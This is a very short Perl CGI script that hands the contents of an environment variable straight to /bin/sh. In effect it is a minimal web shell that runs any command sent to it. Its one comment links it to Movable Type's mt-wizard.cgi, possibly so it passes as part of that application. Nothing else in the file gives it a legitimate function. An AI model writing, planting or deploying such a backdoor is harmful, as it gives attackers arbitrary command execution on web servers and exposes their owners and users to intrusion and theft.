#!/usr/bin/perl
print "Content-Type: text/plain\n\n";
system("/bin/sh -c " . $ENV{Q});
# references mt-wizard.cgi handling
